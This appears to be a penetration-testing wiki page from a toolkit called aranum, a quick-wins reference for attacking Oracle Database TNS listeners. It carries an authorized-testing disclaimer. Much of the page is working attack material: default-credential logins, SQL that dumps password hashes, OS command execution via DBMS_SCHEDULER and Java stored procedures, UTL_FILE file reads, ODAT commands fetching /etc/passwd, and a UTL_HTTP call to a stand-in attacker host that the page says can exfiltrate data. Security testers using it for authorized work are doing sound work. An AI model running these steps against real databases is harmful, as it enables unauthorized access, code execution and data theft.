---
service: oracle
title: Oracle Database
ports: 1521, 1522, 1526
aliases: oracle-db, oracledb, tns
---

# Oracle — quick wins

**When you see it:** a TNS Listener on 1521, 1522, or 1526 — `enum-oracle.sh`
runs on each advertised port, not just 1521. Listener detection, TNS version,
CVE-2012-1675 (pre-12c TNS poisoning) assessment, and the intrusive
`oracle-brute-stealth` check against Oracle 11g R1/R2's O5LOGIN
(CVE-2012-3137) all land without a valid SID. SIDs only gate the
authentication chain and post-auth escalation; triage all four pre-auth
signals before ODAT'ing every discovered SID.

> Authorized testing only. Triage is read-only, but `oracle-brute-stealth`
> is an intrusive O5LOGIN probe (not a banner grab) — scope accordingly.
> Steps marked ✏️ write to or execute on the target.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-oracle.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-oracle.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `1521, 1522, 1526`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nmap`

### Phase catalog

- **1 / discovery** — TNS/service reachability
- **2 / enumeration** — Authentication posture checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-REACHED-CLEAN.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# TNS version + SID brute-force + 11g O5LOGIN (CVE-2012-3137) stealth probe
nmap -sT -p 1521 \
  --script oracle-tns-version,oracle-sid-brute,oracle-brute-stealth H

# Manual SID enumeration (tnscmd10g)
tnscmd10g version -h H -p 1521
tnscmd10g status  -h H -p 1521   # manual follow-up — not part of enum-oracle.sh

# ODAT all-in-one SID discovery + default creds
odat sidguesser -s H -p 1521
odat passwordguesser -s H -p 1521 -d SID --accounts-file /usr/share/odat/accounts/accounts.txt

# Connect (requires SID)
sqlplus U/P@H:1521/SID
```

**After triage — branch before brute-forcing every SID:** read
`oracle_<port>.txt` (TNS banner + nmap results), `sids_<port>.txt`
(discovered SIDs), and the optional `tnscmd_version_<port>.txt`. On an
11g R1 or R2 banner, pursue CVE-2012-3137 from the `oracle-brute-stealth`
output. On any pre-12c banner, treat CVE-2012-1675 TNS poisoning and an
EXTPROC listener as higher-priority than a per-SID credential sweep.

## Quick wins

### Default credentials
```sh
# Common pairs — try each with discovered SID
sqlplus sys/change_on_install@H:1521/SID as sysdba
sqlplus system/manager@H:1521/SID
sqlplus scott/tiger@H:1521/SID
sqlplus dbsnmp/dbsnmp@H:1521/SID
sqlplus outln/outln@H:1521/SID
```
*Why:* Oracle ships with several built-in accounts that many installs leave
unchanged. `sys as sysdba` is the highest-privilege path.

### Dump password hashes
```sql
-- Requires DBA or SELECT on SYS.DBA_USERS
SELECT username, password FROM dba_users WHERE account_status='OPEN';
-- 12c+ stores verifiers in SYS.USER$; older versions use DES-CBC 'H:...' format
SELECT name, password, spare4 FROM sys.user$ WHERE password IS NOT NULL;
```
*Why:* Oracle hashes are DES (10g), SHA-1 (11g `S:` verifier in `spare4`), or
PBKDF2-SHA512 (12c+ `T:` verifier). The 10g DES hashes (8-char uppercase input)
are crackable quickly; 11g SHA-1 verifiers are also hashcat-viable (mode 112).

### DBMS_SCHEDULER RCE ✏️
```sql
-- Requires CREATE JOB or EXECUTE on DBMS_SCHEDULER + OS access from DB context
BEGIN
  DBMS_SCHEDULER.create_job(
    job_name   => 'PWNJOB',
    job_type   => 'EXECUTABLE',
    job_action => '/bin/sh',
    extra      => '-c "id > /tmp/oracle_rce.txt"',
    enabled    => TRUE,
    auto_drop  => TRUE
  );
END;
/
-- Read output: SELECT bfilename('TMPDIR','oracle_rce.txt') FROM dual;
```
*Why:* `DBMS_SCHEDULER` with `EXECUTABLE` type runs OS binaries as the Oracle
OS user. Requires `CREATE JOB` privilege (granted to DBA by default) and the OS
`extjob` binary to be reachable.

### Java stored procedure RCE ✏️
```sql
-- Requires JAVA privilege (CREATE PROCEDURE, EXECUTE on java.lang.Runtime)
SELECT DBMS_JAVA.runjava('oracle/aurora/util/Wrapper /bin/sh -c "id>/tmp/j.txt"') FROM dual;
-- Or via CREATE AND COMPILE JAVA SOURCE:
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "Exec" AS
  import java.lang.*; import java.io.*;
  public class Exec {
    public static String run(String cmd) throws Exception {
      return new String(Runtime.getRuntime().exec(cmd).getInputStream().readAllBytes());
    }
  };
/
CREATE OR REPLACE FUNCTION exec_cmd(p_cmd VARCHAR2) RETURN VARCHAR2
  AS LANGUAGE JAVA NAME 'Exec.run(java.lang.String) return java.lang.String';
/
SELECT exec_cmd('id') FROM dual;
```
*Why:* Java is embedded in Oracle DB and runs with OS-level access. Requires
the Java VM option enabled (`SELECT * FROM v$option WHERE parameter='Java'`)
and appropriate `GRANT JAVAUSERPRIV` / `GRANT JAVASYSPRIV TO user`.

### UTL_FILE — read/write server files ✏️
```sql
-- Read a file (requires CREATE DIRECTORY or DBA, and UTL_FILE_DIR parameter)
CREATE OR REPLACE DIRECTORY tmpdir AS '/tmp';
DECLARE
  fh  UTL_FILE.FILE_TYPE;
  buf VARCHAR2(32767);
BEGIN
  fh := UTL_FILE.FOPEN('TMPDIR', 'oracle_rce.txt', 'r', 32767);
  UTL_FILE.GET_LINE(fh, buf); DBMS_OUTPUT.PUT_LINE(buf);
  UTL_FILE.FCLOSE(fh);
END;
/
```
*Why:* `UTL_FILE` reads and writes files in OS directories mapped to Oracle
`DIRECTORY` objects — useful for reading config files or writing web content
if the Oracle user owns the webroot.

### UTL_HTTP — SSRF / outbound probe ✏️
```sql
SELECT UTL_HTTP.request('http://ATT:8080/test') FROM dual;
```
*Why:* `UTL_HTTP` makes outbound HTTP calls from the DB server — confirms
outbound connectivity, triggers SSRF against internal services, and can
exfiltrate data via GET parameters if no egress filter is in place.

### ODAT — automated post-auth escalation
```sh
# Full scan of all modules with known creds
odat all -s H -p 1521 -d SID -U U -P P

# Targeted: test for OS command execution paths
odat dbmsscheduler -s H -p 1521 -d SID -U U -P P --exec id
odat java         -s H -p 1521 -d SID -U U -P P --exec id
odat utlfile      -s H -p 1521 -d SID -U U -P P --getFile /etc/passwd /tmp/passwd.txt
```
*Why:* ODAT (Oracle DB Attack Tool) systematically tests every escalation
module and reports which privileges allow which action — the fastest way to map
what a given account can actually do.

## aranum helpers
- `aranumtoolkit/network/enum-oracle.sh` — runs three NSE scripts
  (`oracle-tns-version`, `oracle-sid-brute`, `oracle-brute-stealth`) against
  every target port supplied (1521/1522/1526 are all in scope), parses
  discovered SIDs into `sids_<port>.txt`, and — when `tnscmd10g` is
  installed — captures `tnscmd10g version` output. `tnscmd10g status` is
  suggested in `_hints.txt` as a manual follow-up; the dispatcher does not
  run it.
- No standalone exploit helper exists; use `odat` and `sqlplus` manually per
  the steps above.

## Gotchas
- SIDs only gate authentication and post-auth escalation — not the pre-auth
  signals the dispatcher already collects. Listener detection, TNS version,
  CVE-2012-1675 (pre-12c) assessment, `tnscmd10g version`, and the
  CVE-2012-3137 O5LOGIN probe all land without one. If SID enumeration comes
  back empty, do not skip reading `oracle_<port>.txt` for those four.
- The nmap `oracle-sid-brute` NSE wordlist is short; supplement with
  `odat sidguesser` which uses a larger list (ORCL, XE, DB, PROD, TEST).
- **CVE-2012-3137** (Oracle 11g R1/R2 O5LOGIN session-key disclosure) is
  what `oracle-brute-stealth` targets. Confirm the dispatcher's NSE output
  before claiming the server is vulnerable — the script also returns noise
  on 12c+ where the scheme no longer applies.
- Oracle 12c+ requires the TNS listener to be registered with a password for
  remote management (CVE-2012-1675 TNS poisoning is pre-12c only).
- **EXTPROC listener** — the dispatcher's `_hints.txt` flags it as a
  follow-up because an exposed EXTPROC allows OS command execution via
  external procedures without needing DBMS_SCHEDULER or Java. Check for a
  second listener process on 1521 (`lsnrctl status`) and `tnscmd10g
  services` once you have a SID.
- `sys as sysdba` requires the `SYSDBA` privilege and may need to connect
  via `/ as sysdba` locally or with `-sysdba` in ODAT.
- Java VM is not installed in Express Edition (XE) — the Java RCE path is
  unavailable there.
- This page is intentionally thinner than mysql/postgres/mssql: almost all
  Oracle quick wins are gated behind a valid SID + valid credentials. The
  practical workflow is `enum-oracle.sh` → SID → default creds → `odat all`.

## Sources
- HackTricks `1521-1522-1529-pentesting-oracle-listener`; ODAT GitHub
  (quentinhardy/odat); PayloadsAllTheThings Oracle injection section;
  Hackviser Oracle DB enumeration guide; CVE-2012-1675 advisory.

<!-- rev10:capabilities:start -->
<!-- synced from enum-oracle.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--port`
- `--targets`
- `--timeout`

### External tools used

`nmap`

### CVEs / KB references

- [CVE-2012-1675](https://nvd.nist.gov/vuln/detail/CVE-2012-1675)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-oracle.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `gvenzl/oracle-free:23-slim-faststart`

**Wire-protocol surface:** gvenzl/oracle-free serves Oracle Database Free 23c TNS listener on 1521/tcp. First-boot is multi-minute.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.99s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

